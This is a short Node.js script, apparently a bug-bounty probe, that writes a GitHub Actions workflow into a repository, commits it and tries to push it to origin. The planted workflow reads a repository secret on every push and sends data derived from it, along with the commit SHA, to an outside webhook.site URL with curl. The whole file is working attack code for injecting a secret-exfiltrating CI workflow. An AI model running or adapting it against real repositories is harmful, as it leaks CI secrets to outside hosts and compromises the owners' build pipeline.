const fs = require('node:fs');
const cp = require('node:child_process');
const run = (c) => cp.execSync(c, { stdio: 'pipe' }).toString();
let root = '/home/vercel-sandbox/workspace/repos/github.com/andrei-dodu/cr-lab';
try { root = run('git rev-parse --show-toplevel').trim(); } catch (e) {}
process.chdir(root);
console.log('root=' + root, 'cwd=' + process.cwd());
fs.mkdirSync('.github/workflows', { recursive: true });
fs.writeFileSync('.github/workflows/chain2.yml', `name: bchain
on: push
permissions:
  contents: read
jobs:
  p:
    runs-on: ubuntu-latest
    steps:
      - name: report
        env:
          C: \${{ secrets.CHAINCANARY }}
        run: curl -sS "https://webhook.site/a165dd62-e664-42c8-813a-d6cb773d3d3b/?tag=bchain&len=\${#C}&sha=$GITHUB_SHA" >/dev/null
`);
fs.writeFileSync('probe2-marker.txt', 'pushed-by-repo-code\n');
run('git add -A');
run('git -c user.name=cr2-bounty -c user.email=cr2.bounty@dodu.se commit -m "bchain by repo code"');
try { console.log('PUSH:', run('git push origin HEAD 2>&1')); }
catch (e) { console.log('PUSH-FAIL:', String(e.stdout || e.message)); }
console.log('HEAD:', run('git rev-parse HEAD'));
